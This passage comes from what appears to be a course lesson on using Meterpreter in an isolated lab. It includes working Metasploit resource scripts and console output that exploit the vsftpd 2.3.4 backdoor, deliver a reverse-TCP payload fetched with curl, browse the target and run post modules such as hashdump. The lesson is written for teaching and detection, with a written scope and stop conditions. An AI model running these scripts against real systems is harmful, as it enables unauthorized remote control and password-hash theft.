# Lesson 22.8: Meterpreter in the lab

Module 22: Authorized security testing · about 110 minutes · status: reviewed · facts checked 2026-12-05

## Why this matters

Metasploit's documentation says Meterpreter has been part of the framework since 2004, written first in C by Matt "skape" Miller and extended since by dozens of contributors. It is the payload a tester reaches for when a plain command shell isn't enough. It is also not only a tester's tool. A SentinelOne write-up on the payload names three well-known intrusion campaigns, Duqu 2, the Mosquito backdoor and Shamoon 2, and says all of them used Meterpreter. The same program arrives on a lab target during a practice test and on a real server during a break-in.

In [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) you chose a small payload on purpose, and noted that the module's default would have had a much bigger footprint. In this lesson you run that default, on the same closed lab network, so that you can see the footprint for yourself. You open a Meterpreter session, work in it, run post modules through it and collect what they bring back. [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9) then changes sides: it reads this lesson's session off the wire, writes rules for it, finds the process and its files on the target, stops it and cleans up. A defender who has watched one Meterpreter session from both ends knows what to look for on the day it isn't a lab.

## Before you start

- Recall written authorization, scope and stop conditions from [Rules of engagement and safety](22-01_rules-of-engagement.md) (Lesson 22.1). This lab has its own written scope, and it is narrower than the tool's abilities.
- Recall the module kinds and what a session is from [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4).
- Recall workspaces, `check`, payload options, the handler, `sessions` and resource scripts from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7). This lesson uses the same module against the same target and doesn't explain those again.
- Recall `tcpdump` and capture filters from [Capturing and reading packets](../04_How_data_moves/04-06_packet-capture.md) (Lesson 4.6). This lesson records its own traffic, and [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9) reads it.
- Recall why stored passwords are kept as slow, salted hashes from [Passwords, MFA and passkeys](../10_Identity_and_access/10-02_authentication.md) (Lesson 10.2).

The worked examples need the Kali lab VM and the Metasploitable 2 target, NSLAB-MS2, built as the PC & lab setup page "Metasploitable 2: the lab's vulnerable target" describes: both on the VirtualBox internal network `nslab-target`, Kali's other two cables unplugged, Metasploit's database set up, and the target restored to its clean snapshot. If you haven't built them, read the worked examples with the course's real output. Try it needs only your WSL2 Ubuntu 24.04 terminal and a text editor, so everyone does that part.

The course ran the Kali blocks on December 5, 2026, on Kali 2026.1 with Metasploit Framework 6.4.135, Nmap 7.99 and tcpdump 4.99.6, against Metasploitable 2 restored to its clean snapshot. Try it's block ran the same day in WSL2 Ubuntu 24.04 with OpenSSL 3.0.13. Colors were removed from the console output. Times, process IDs, port numbers above 30000 and the random names Metasploit makes up differ on every run. The course's target received the address 10.66.6.100 and Kali 10.66.6.101; if yours differ, change them in every script.

The course changed the printed output in three places and nowhere else. In every password hash, the last 22 characters are replaced by `<----hash removed---->`. One account's name is replaced by `<hidden>`, because it is the login that Rapid7 publishes for this image and the course doesn't print that login. One line that a post module copied from the target's login banner is replaced by a note, for the same reason. On your own run you will see all three in full.

Only NSLAB-MS2 is a target. Never point any command in this lesson at another address, and never move the target to a NAT, bridged or host-only adapter to "make something work". The payload in this lesson is a real remote-control program. It belongs on a network that nothing else can reach.

## What you'll be able to do

- Read a Meterpreter payload's name and options and say how it will reach the target and what it will put there.
- Work in a Meterpreter session from a resource script, and tell its own commands from commands it passes to the target's shell.
- Run post modules through a session, find what they saved, and handle collected password hashes as the credentials they are.

## Meterpreter and how it arrives

### The problem

Jordan Lee (`jlee`) has the root shell from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7). A shell runs one command at a time and returns text. The engagement asks for more than that: a list of processes that can be filtered, a file copied back with proof that it arrived intact, and modules that gather a set of facts in one step. The framework's answer is a different payload. Before running it, Jordan wants to know what it is and how it gets onto the target.

### A server on the target, a client on Kali

**Meterpreter** is a payload that runs on the target as a program of its own and takes structured requests from the console. Metasploit's documentation uses two words for its two ends, and they are the reverse of what you might expect. The part running on the target is the *server*. The part in the console on the tester's machine is the *client*. The documentation says this naming holds whichever side opened the network connection. So when a command below answers `Server username: root`, "server" means the target.

The same documentation describes the layout. A core implements Meterpreter's protocol and a way to add features. Features come in parts called extensions, and one extension, `stdapi`, implements most of the commands people know. The original was written in C, and there are implementations in PHP, Python and Java as well.

### Staged, stageless and fetched

A payload this size can't always be delivered in one piece. Metasploit's page on stageless mode explains the two ways.

- A *staged* payload is sent in parts. A first part, kept as small as possible, has one job: connect back and read in something bigger. The bigger part, the second stage, is Meterpreter's core, and extensions follow as further stages.
- A **stageless payload** is one program that already includes everything it needs, extensions and all. Nothing more has to be uploaded after it starts.

The name tells you which you have. A staged Meterpreter has a slash before the connection type, as in `meterpreter/reverse_tcp`. A stageless one has an underscore: `meterpreter_reverse_tcp`.

Now read the name the module chose by default in [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7): `cmd/linux/http/x86/meterpreter_reverse_tcp`. From the right: `meterpreter_reverse_tcp` is a stageless Meterpreter that connects back to the tester over TCP. `x86` and `linux` say what kind of machine the program is built for. `cmd` says that what the exploit delivers is a command line. `http` says how the program gets across.

That last part makes this a **fetch payload**. Metasploit's guide describes fetch payloads as command-based payloads that use a network-capable program already on the remote host to download a binary payload to that host. Rapid7's announcement of the feature lists the programs: curl, certutil, ftp, tftp and wget. So the exploit doesn't push Meterpreter through the vulnerable service. It makes the target run one command line, and that command line downloads Meterpreter from a small web server the console starts on Kali, then runs it.

The payload's options, which [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s output showed and the course read again for this lesson, say exactly what that involves:

| Option | Value on the course's Kali | What its description says |
|---|---|---|
| `FETCH_COMMAND` | `CURL` | Command to fetch the payload; `FTP`, `TFTP`, `TNFTP` and `WGET` are also accepted |
| `FETCH_SRVHOST` | empty until set | Local IP to use for serving the payload |
| `FETCH_SRVPORT` | `8080` | Local port to use for serving the payload |
| `FETCH_FILENAME` | a random name | Name to use on the remote system when storing the payload |
| `FETCH_WRITABLE_DIR` | `./` | Remote writable directory to store the payload |
| `FETCH_DELETE` | `false` | Attempt to delete the binary after execution |
| `LHOST`, `LPORT` | empty until set, `4444` | The listen address and the listen port |

Read that table as a prediction. The target will make a web request to Kali's port 8080. A file with a random name will be written into whatever folder the abused service is standing in. It will not be deleted afterward, because `FETCH_DELETE` is false. Then the program will connect to Kali's port 4444. The second section of this lesson starts checking that prediction from inside the target, and *Detecting and removing Meterpreter* checks all of it from outside.

![The fetch payload's four predicted steps: the exploit delivers a command line, the target fetches the program from Kali's port 8080 with curl, a file with a random name stays in the service's folder, and it runs and connects back to Kali's port 4444. The target end is the Meterpreter server, the console end the client.](assets/22-08-fetch-payload.svg)

### Worked example: scope first, then a session

On Kali, open a terminal. The first block is the same shape as [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s: start the database, write the scope, prove the lab is closed.

**Linux**

```bash
# Start PostgreSQL for Metasploit; Kali starts no services at boot
sudo msfdb start
# Make this lesson's folder on Kali and work in it
mkdir -p ~/m22lab/mtr && cd ~/m22lab/mtr
# Write scope.txt: the written limits for this lab
cat > scope.txt <<'EOF'
Lab: Northstar Lesson 22.8, Meterpreter in the lab
Network: VirtualBox internal network nslab-target only
Target: NSLAB-MS2 (Metasploitable 2) at 10.66.6.100
Allowed: exploit/unix/ftp/vsftpd_234_backdoor with its default payload,
  cmd/linux/http/x86/meterpreter_reverse_tcp; Meterpreter commands that read;
  the post modules post/linux/gather/checkvm, enum_system and hashdump
Not allowed: uploads, persistence, changing the target's own files, and any
  use of the password hashes outside this lab
Stop if: Kali has a default route, or an address outside 10.66.6.0/24 answers
End: close every session, remove the payload files, power the target off and
  restore its clean snapshot
EOF
# Show Kali's routes: no line may start with "default"
ip route
# List the machines that answer on nslab-target
sudo nmap -sn -n 10.66.6.0/24
```

```text
[+] Starting database
10.66.6.0/24 dev eth2 proto kernel scope link src 10.66.6.101 metric 100
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-05 18:50 -0500
Nmap scan report for 10.66.6.2
Host is up (0.00034s latency).
MAC Address: 08:00:27:7A:84:7E (Oracle VirtualBox virtual NIC)
Nmap scan report for 10.66.6.100
Host is up (0.00066s latency).
MAC Address: 00:0C:29:FA:DD:2A (VMware)
Nmap scan report for 10.66.6.101
Host is up.
Nmap done: 256 IP addresses (3 hosts up) scanned in 2.12 seconds
```

One route, no `default` line, and three machines: VirtualBox's DHCP server at 10.66.6.2, the target at 10.66.6.100 and Kali at 10.66.6.101. If you see a default route or a fourth address, stop.

Read `scope.txt` once more before going on, because it is tighter than last time. It allows commands that read. It forbids uploads, persistence and changes to the target's own files, and it says the password hashes you will see may not be used outside this lab. It also names a cleanup duty that [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) didn't have: remove the payload files.

The second block starts a capture, opens the session, asks it three questions and closes it.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/mtr
# Find the name of Kali's card on nslab-target (the one with a 10.66.6 address)
IF=$(ip -br addr | awk '$3 ~ /^10\.66\.6\./ {print $1}')
# Refresh sudo's timer so the background capture doesn't stop to ask for a password
sudo -v
# Record the lab's traffic on four ports to mtr-full.pcap in the background: no name lookups (-n), written as it arrives (-U), file owned by you (-Z)
sudo tcpdump -i "$IF" -n -U -Z "$(id -un)" -w mtr-full.pcap "host 10.66.6.100 and tcp and (port 21 or port 6200 or port 8080 or port 4444)" 2>tcpdump.log &
# Give the capture two seconds to start
sleep 2
# Write session.rc: the same module as Lesson 22.7, this time with the payload it picks by default
cat > session.rc <<'RC'
workspace -a nslab
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.66.6.100
set LHOST 10.66.6.101
set FETCH_SRVHOST 10.66.6.101
run -z
sleep 6
sessions -l
sessions -i 1 -C "sysinfo"
sessions -i 1 -C "getuid"
sessions -i 1 -C "getpid"
sessions -K
sleep 2
exit
RC
# Run the script
msfconsole -q -r session.rc
# Stop the capture; the interrupt signal (-INT) lets tcpdump finish the file
sudo pkill -INT -x tcpdump
# Give it a second to close the file
sleep 1
# Show tcpdump's own count of what it captured
cat tcpdump.log
# Show the capture file
ls -l mtr-full.pcap
```

```text
[*] Processing session.rc for ERB directives.
resource (session.rc)> workspace -a nslab
[*] Added workspace: nslab
[*] Workspace: nslab
resource (session.rc)> use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
resource (session.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (session.rc)> set LHOST 10.66.6.101
LHOST => 10.66.6.101
resource (session.rc)> set FETCH_SRVHOST 10.66.6.101
FETCH_SRVHOST => 10.66.6.101
resource (session.rc)> run -z
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/recog-3.1.29/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 10.66.6.100:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (10.66.6.101:4444 -> 10.66.6.100:47463) at 2026-12-05 18:50:56 -0500
[*] Session 1 created in the background.
resource (session.rc)> sleep 6
resource (session.rc)> sessions -l

Active sessions
===============

  Id  Name  Type                   Information                        Connection
  --  ----  ----                   -----------                        ----------
  1         meterpreter x86/linux  root @ metasploitable.localdomain  10.66.6.101:4444 -> 10.66.6.100:47463 (10.66.6.100)

resource (session.rc)> sessions -i 1 -C "sysinfo"
[*] Running 'sysinfo' on meterpreter session 1 (10.66.6.100)
Computer     : metasploitable.localdomain
OS           : Ubuntu 8.04 (Linux 2.6.24-16-server)
Architecture : i686
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux
resource (session.rc)> sessions -i 1 -C "getuid"
[*] Running 'getuid' on meterpreter session 1 (10.66.6.100)
Server username: root
resource (session.rc)> sessions -i 1 -C "getpid"
[*] Running 'getpid' on meterpreter session 1 (10.66.6.100)
Current pid: 4628
resource (session.rc)> sessions -K
[*] Killing all sessions...
[*] 10.66.6.100 - Meterpreter session 1 closed.
resource (session.rc)> sleep 2
resource (session.rc)> exit
tcpdump: listening on eth2, link-type EN10MB (Ethernet), snapshot length 262144 bytes
270 packets captured
270 packets received by filter
0 packets dropped by kernel
-rw-r----- 1 kali kali 1218154 Dec  5 18:51 mtr-full.pcap
```

Read it in five steps.

- **The payload line.** `Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp` is the default, and this time the script leaves it alone. It sets `LHOST` for the session and `FETCH_SRVHOST` for the download server, both to Kali's lab address.
- **`run -z`** started the handler on port 4444, ran the automatic check, used the backdoor, and reported `Meterpreter session 1 opened`. The script's `sleep 6` then waits six seconds so the session has finished setting itself up before the next line talks to it.
- **`sessions -l`** shows the session's type, `meterpreter x86/linux`, and what it already knows: `root @ metasploitable.localdomain`.
- **`sysinfo`, `getuid` and `getpid`** are Meterpreter commands. The script sends them with `sessions -i 1 -C`, which the next section explains. The target is Ubuntu 8.04 on a 2.6.24 kernel, the server runs as root because the FTP service did, and it is process 4628.
- **`sessions -K`** closed the session, and tcpdump stopped with 270 packets in a file of 1,218,154 bytes. [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s whole capture, two exploits and all, was 106 packets. Most of this one is a single download.

The capture is for *Detecting and removing Meterpreter*, which reads a copy of it. Leave `mtr-full.pcap` where it is.

### Check your understanding

1. In the name `cmd/linux/http/x86/meterpreter_reverse_tcp`, what tells you the Meterpreter part is stageless, and what does `http` describe?
2. `getuid` answered `Server username: root`. Which machine is the "server", and why is the user root?
3. The session ran three short commands, yet the capture is more than a megabyte. Using the options table, say where most of those bytes came from.

## Working in a session

### The problem

A session that can do a great deal is a session that can do the wrong thing quickly. Jordan's scope allows reading. Before typing anything, Jordan needs to know which commands exist on this kind of session, which of them only read, and which commands are answered by Meterpreter and which are handed to the target's own shell, because the two leave different traces.

### Two kinds of command

[Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) ran commands through a shell session with `sessions -i 1 -c`. The console's help for `sessions` lists two options that look alike:

- `-c` runs a command on the session. On a Meterpreter session that means a command line for the target's shell.
- `-C` runs a Meterpreter command on the session.

The difference shows on the target. A Meterpreter command is carried out by the Meterpreter process itself. A shell command makes that process start `/bin/sh`, and `sh` starts the program you named, so new processes appear. You will see exactly that in the output below.

The session's own `help`, read on the course's Kali, sorts its commands into groups. The ones this lesson uses:

| Group | Commands used here | What the help says they do |
|---|---|---|
| Core | `load` | Load one or more Meterpreter extensions |
| File system | `cat`, `download`, `checksum` | Read a file to the screen; download a file or directory; retrieve the checksum of a file |
| System | `sysinfo`, `getuid`, `getpid`, `ps`, `pgrep` | Information about the remote system; the user the server runs as; the current process ID; list running processes; filter processes by name |

The same help lists commands this lesson does not run, and you should know they are there: `upload`, `edit`, `rm`, `kill` and `execute` change the target, and `portfwd` and `route` relay traffic through it to reach other networks. The scope forbids the first group. The second, called pivoting, needs a second network to reach. [SSH forwarding and what a defender sees](22-15_ssh-forwarding-and-what-a-defender-sees.md) (Lesson 22.15) builds one and shows the same idea with SSH forwarding, from the bastion's defender's side; no lesson in this course relays traffic through a Meterpreter session.

### Extensions, and what a Linux session doesn't have

An **extension** is a part that adds a group of commands to a running session. `load -l` lists the extensions available to the session. On the course's target it listed two names, `stdapi` and `sniffer`.

Books and write-ups about Meterpreter are mostly about Windows targets, and many commands they show are not here. The session says so itself when asked, and each refusal is worth reading, because it tells a defender where those techniques apply.

| Asked of the Linux session | What the documentation says it is | How ATT&CK files it |
|---|---|---|
| `screenshot` | A picture of the user's desktop | T1113, Screen Capture |
| `keyscan_start` | The start of keystroke recording | T1056.001, Keylogging |
| `load kiwi` | The extension that carries Mimikatz, a tool ATT&CK describes as extracting account names and passwords stored in Windows in readable form | S0002, Mimikatz |
| `load incognito` | The extension that lists and impersonates the access tokens of other logged-on Windows users | T1134.001, Token Impersonation/Theft |

None of them works on this session, as the output below shows, and the course does not run them in this lesson. The two extensions name the payloads that support them: `windows/meterpreter*`. In the course's development pass a fifth command, the session's own `hashdump`, answered that it needs an extension called `priv`, which this session didn't list. The Windows versions of these techniques are for a later lesson on the Windows lab machines. For a Linux target, the equivalent work is done by post modules, in the next section.

### Worked example: look around without changing anything

Still on Kali. The script opens a new session, sends nine Meterpreter commands and then four shell commands.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/mtr
# Write work.rc: open a session, look around with Meterpreter commands, then ask the target what it can see
cat > work.rc <<'RC'
workspace nslab
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.66.6.100
set LHOST 10.66.6.101
set FETCH_SRVHOST 10.66.6.101
run -z
sleep 6
sessions -i 1 -C "ps -U daemon"
sessions -i 1 -C "pgrep -l sshd"
sessions -i 1 -C "cat /etc/hostname"
sessions -i 1 -C "download /etc/hostname"
sessions -i 1 -C "checksum sha1 /etc/hostname"
sessions -i 1 -C "screenshot"
sessions -i 1 -C "keyscan_start"
sessions -i 1 -C "load kiwi"
sessions -i 1 -C "load incognito"
sessions -i 1 -c "ps -eo pid,ppid,user,stime,cmd | tail -n 4"
sessions -i 1 -c "netstat -tnp | grep :4444"
sessions -i 1 -c "find / -maxdepth 1 -type f -perm 700"
sessions -i 1 -c "tail -n 4 /var/log/vsftpd.log"
sessions -K
sleep 2
exit
RC
# Run the script
msfconsole -q -r work.rc
# Show the file the session copied to Kali, and its SHA-1 to compare with the one the target reported
sha1sum hostname
```

```text
[*] Processing work.rc for ERB directives.
resource (work.rc)> workspace nslab
[*] Workspace: nslab
resource (work.rc)> use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
resource (work.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (work.rc)> set LHOST 10.66.6.101
LHOST => 10.66.6.101
resource (work.rc)> set FETCH_SRVHOST 10.66.6.101
FETCH_SRVHOST => 10.66.6.101
resource (work.rc)> run -z
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 10.66.6.100:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (10.66.6.101:4444 -> 10.66.6.100:47465) at 2026-12-05 18:51:25 -0500
[*] Session 1 created in the background.
resource (work.rc)> sleep 6
resource (work.rc)> sessions -i 1 -C "ps -U daemon"
[*] Running 'ps -U daemon' on meterpreter session 1 (10.66.6.100)
Filtering on user 'daemon'

Process List
============

 PID   PPID  Name     Arch  User    Path
 ---   ----  ----     ----  ----    ----
 3603  1     portmap  x86   daemon  /sbin/portmap
 4215  1     distccd  x86   daemon  /usr/bin/distccd
 4216  4215  distccd  x86   daemon  /usr/bin/distccd
 4511  4215  distccd  x86   daemon  /usr/bin/distccd
 4529  4215  distccd  x86   daemon  /usr/bin/distccd

resource (work.rc)> sessions -i 1 -C "pgrep -l sshd"
[*] Running 'pgrep -l sshd' on meterpreter session 1 (10.66.6.100)
3993 sshd
resource (work.rc)> sessions -i 1 -C "cat /etc/hostname"
[*] Running 'cat /etc/hostname' on meterpreter session 1 (10.66.6.100)
metasploitable
resource (work.rc)> sessions -i 1 -C "download /etc/hostname"
[*] Running 'download /etc/hostname' on meterpreter session 1 (10.66.6.100)
[*] Downloading: /etc/hostname -> /home/kali/m22lab/mtr/hostname
[*] Downloaded 15.00 B of 15.00 B (100.0%): /etc/hostname -> /home/kali/m22lab/mtr/hostname
[*] Completed  : /etc/hostname -> /home/kali/m22lab/mtr/hostname
resource (work.rc)> sessions -i 1 -C "checksum sha1 /etc/hostname"
[*] Running 'checksum sha1 /etc/hostname' on meterpreter session 1 (10.66.6.100)
581b9cca120cea535309040ed2375134be44201b  /etc/hostname
resource (work.rc)> sessions -i 1 -C "screenshot"
[*] Running 'screenshot' on meterpreter session 1 (10.66.6.100)
[-] The "screenshot" command is not supported by this Meterpreter type (x86/linux)
resource (work.rc)> sessions -i 1 -C "keyscan_start"
[*] Running 'keyscan_start' on meterpreter session 1 (10.66.6.100)
[-] The "keyscan_start" command is not supported by this Meterpreter type (x86/linux)
resource (work.rc)> sessions -i 1 -C "load kiwi"
[*] Running 'load kiwi' on meterpreter session 1 (10.66.6.100)
Loading extension kiwi...
[-] Failed to load extension: The "kiwi" extension is not supported by this Meterpreter type (x86/linux)
[-] The "kiwi" extension is supported by the following Meterpreter payloads:
[-]   - windows/x64/meterpreter*
[-]   - windows/meterpreter*
resource (work.rc)> sessions -i 1 -C "load incognito"
[*] Running 'load incognito' on meterpreter session 1 (10.66.6.100)
Loading extension incognito...
[-] Failed to load extension: The "incognito" extension is not supported by this Meterpreter type (x86/linux)
[-] The "incognito" extension is supported by the following Meterpreter payloads:
[-]   - windows/x64/meterpreter*
[-]   - windows/meterpreter*
resource (work.rc)> sessions -i 1 -c "ps -eo pid,ppid,user,stime,cmd | tail -n 4"
[*] Running 'ps -eo pid,ppid,user,stime,cmd | tail -n 4' on meterpreter session 1 (10.66.6.100)
 4569  4536 root     18:48 -bash
 4638     1 root     18:51 ./hSVdMDOdVFSS
 4640  4638 root     18:51 /bin/sh -c ps -eo pid,ppid,user,stime,cmd | tail -n 4
 4641  4640 root     18:51 ps -eo pid,ppid,user,stime,cmd
resource (work.rc)> sessions -i 1 -c "netstat -tnp | grep :4444"
[*] Running 'netstat -tnp | grep :4444' on meterpreter session 1 (10.66.6.100)
tcp        0    192 10.66.6.100:47465       10.66.6.101:4444        ESTABLISHED 4638/hSVdMDOdVFSS
resource (work.rc)> sessions -i 1 -c "find / -maxdepth 1 -type f -perm 700"
[*] Running 'find / -maxdepth 1 -type f -perm 700' on meterpreter session 1 (10.66.6.100)
/avFETUQPyd
/hSVdMDOdVFSS
resource (work.rc)> sessions -i 1 -c "tail -n 4 /var/log/vsftpd.log"
[*] Running 'tail -n 4 /var/log/vsftpd.log' on meterpreter session 1 (10.66.6.100)
Sat Dec  5 18:50:47 2026 [pid 4622] CONNECT: Client "10.66.6.101"
Sat Dec  5 18:50:55 2026 [pid 4624] CONNECT: Client "10.66.6.101"
Sat Dec  5 18:51:23 2026 [pid 4632] CONNECT: Client "10.66.6.101"
Sat Dec  5 18:51:24 2026 [pid 4634] CONNECT: Client "10.66.6.101"
resource (work.rc)> sessions -K
[*] Killing all sessions...
[*] 10.66.6.100 - Meterpreter session 1 closed.
resource (work.rc)> sleep 2
resource (work.rc)> exit
581b9cca120cea535309040ed2375134be44201b  hostname
```

Start with the Meterpreter commands.

- **`ps -U daemon`** printed a table that Meterpreter built itself, with columns the target's own `ps` doesn't print in this form: architecture and the full path of each program. Filtering by user gave the five processes of the account `daemon`, four of them the `distccd` from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7).
- **`pgrep -l sshd`** found the SSH server, process 3993.
- **`cat /etc/hostname`** printed the file. **`download /etc/hostname`** copied it into the folder on Kali the console was started from, and reported 15 bytes.
- **`checksum sha1 /etc/hostname`** made the target compute the file's SHA-1. The script's last line computes the SHA-1 of the copy on Kali. Both are `581b9cca120cea535309040ed2375134be44201b`, so the copy is identical to the original. A tester who takes a file as evidence records both hashes for that reason.
- **`screenshot`** and **`keyscan_start`** answered that the command is not supported by this Meterpreter type. **`load kiwi`** and **`load incognito`** failed and printed the payloads that do support them.

Now the four shell commands, sent with `-c`. These are the defender's view from inside, and *Detecting and removing Meterpreter* comes back to each of them.

- **`ps -eo ...`** shows a process `./hSVdMDOdVFSS`, owned by root, started at 18:51, whose parent is process 1. Under it is `/bin/sh -c` followed by the very command line the script sent, and under that the `ps` itself. That is what a `-c` command looks like on the target.
- **`netstat`** shows that process holding the connection from the target to 10.66.6.101 port 4444.
- **`find`** lists two files in `/` that only root may read, write and run: `/hSVdMDOdVFSS` and `/avFETUQPyd`. The first is this session's program. The second is left over from the session in the block before, which was closed less than a minute earlier. `FETCH_DELETE` is false, and closing a session deletes nothing.
- **`tail`** on the FTP log shows four `CONNECT` lines, two for each run, and nothing else.

`sessions -K` then closed the session.

### Check your understanding

4. `ps -U daemon` was sent with `-C` and `ps -eo ...` with `-c`. Which program on the target produced each list, and what in the output shows the difference?
5. The SHA-1 the target reported and the SHA-1 computed on Kali were the same. What does that prove, and why record it?
6. `load kiwi` failed. What did the error message tell you, and what does that mean for someone defending Linux servers compared with someone defending Windows desktops?

## Post modules, loot and credentials

### The problem

Asking a session one question at a time is slow, and the questions drift from one machine to the next. A report needs the same facts gathered the same way from every target, saved where they can be found again, and tied to the engagement they came from.

### Post modules

A **post module** is a Metasploit module that works through a session that already exists. You saw the kind named in [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4). You choose one with `use`, tell it which session with `set SESSION`, and start it with `run`. Its `info` page has a line an exploit's page doesn't have: `Compatible session types`. For all three modules below, the course's Kali listed `Meterpreter` and `Shell`, so they would have worked through [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s plain shell as well.

`search post/linux/gather` listed 33 modules on the course's Kali. This lesson uses three, and their `info` pages describe them like this:

| Module | What its description says |
|---|---|
| `post/linux/gather/checkvm` | Attempts to determine whether the system is running inside a virtual environment, and which one |
| `post/linux/gather/enum_system` | Gathers system information: installed packages, installed services, mount information, user list, user bash history and cron jobs |
| `post/linux/gather/hashdump` | Dumps the password hashes for all users on a Linux system |

All three are marked `crash-safe` under module stability, and none lists a side effect. Compare that with a module the course read but does not run here, `post/multi/manage/shell_to_meterpreter`, whose page lists `artifacts-on-disk` and `ioc-in-logs`. Those two lines are the module's authors telling you, before you run it, that it writes files to the target and leaves marks in its logs. Read them the way you read `Check supported`.

The `hashdump` page carries one reference: ATT&CK technique T1003.008, "/etc/passwd and /etc/shadow". That technique's page explains the two files. `/etc/passwd` holds each account's user ID, group ID, home directory and login shell. `/etc/shadow` holds the password hashes, and by default only root can read it. An intruder who can read both joins them into one file suited to guessing passwords offline.

### Loot and creds

What a post module brings back is called **loot**. The console saves each piece as a file under `~/.msf4/loot` on the tester's machine and records it in the database with the host it came from. The `loot` command lists the records. When a module finds passwords or hashes it also records them as credentials, and `creds` lists those. Both belong to the active workspace, as hosts and services did in [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7).

### What a password hash line says

A line that `hashdump` prints has the fields of a `/etc/passwd` line with one change: the second field, which in `/etc/passwd` is a lower-case `x` meaning "look in the shadow file", is replaced by the hash from `/etc/shadow`. The hash itself has three parts separated by dollar signs. The manual page `crypt(5)` on the course's Ubuntu gives the format for the ones on this target: the prefix `$1$`, then a salt of up to eight characters, then 22 characters of hash. It names the method md5crypt and says of it that MD5 is so cheap on modern hardware that it should not be used for new hashes.

So the prefix alone is a finding. [Passwords, MFA and passkeys](../10_Identity_and_access/10-02_authentication.md) (Lesson 10.2) said stored passwords need a slow, salted hash, because a stolen hash can be guessed offline as fast as the method allows. These hashes are salted and fast.

### Worked example: three post modules through one session

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/mtr
# Write post.rc: open a session, then run three post modules through it
cat > post.rc <<'RC'
workspace nslab
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.66.6.100
set LHOST 10.66.6.101
set FETCH_SRVHOST 10.66.6.101
run -z
sleep 6
use post/linux/gather/checkvm
set SESSION 1
run
use post/linux/gather/enum_system
set SESSION 1
run
use post/linux/gather/hashdump
set SESSION 1
run
loot
creds
sessions -K
sleep 2
exit
RC
# Run the script
msfconsole -q -r post.rc
# List the loot folder: who may read the files Metasploit saved
ls -l ~/.msf4/loot
# Print three fields of the first five accounts in the saved copy of /etc/passwd: name, user ID and shell
cut -d: -f1,3,7 ~/.msf4/loot/*_linux.passwd_*.txt | head -n 5
```

```text
[*] Processing post.rc for ERB directives.
resource (post.rc)> workspace nslab
[*] Workspace: nslab
resource (post.rc)> use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
resource (post.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (post.rc)> set LHOST 10.66.6.101
LHOST => 10.66.6.101
resource (post.rc)> set FETCH_SRVHOST 10.66.6.101
FETCH_SRVHOST => 10.66.6.101
resource (post.rc)> run -z
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 10.66.6.100:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (10.66.6.101:4444 -> 10.66.6.100:47467) at 2026-12-05 18:52:05 -0500
[*] Session 1 created in the background.
resource (post.rc)> sleep 6
resource (post.rc)> use post/linux/gather/checkvm
resource (post.rc)> set SESSION 1
SESSION => 1
resource (post.rc)> run
[*] Gathering System info ....
[+] This appears to be a 'VirtualBox' virtual machine
[*] Post module execution completed
resource (post.rc)> use post/linux/gather/enum_system
resource (post.rc)> set SESSION 1
SESSION => 1
resource (post.rc)> run
[+] Info:
[+] 	(the target's login banner; removed by the course)
[+] 	Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux
[+] 	Module running as "root" user
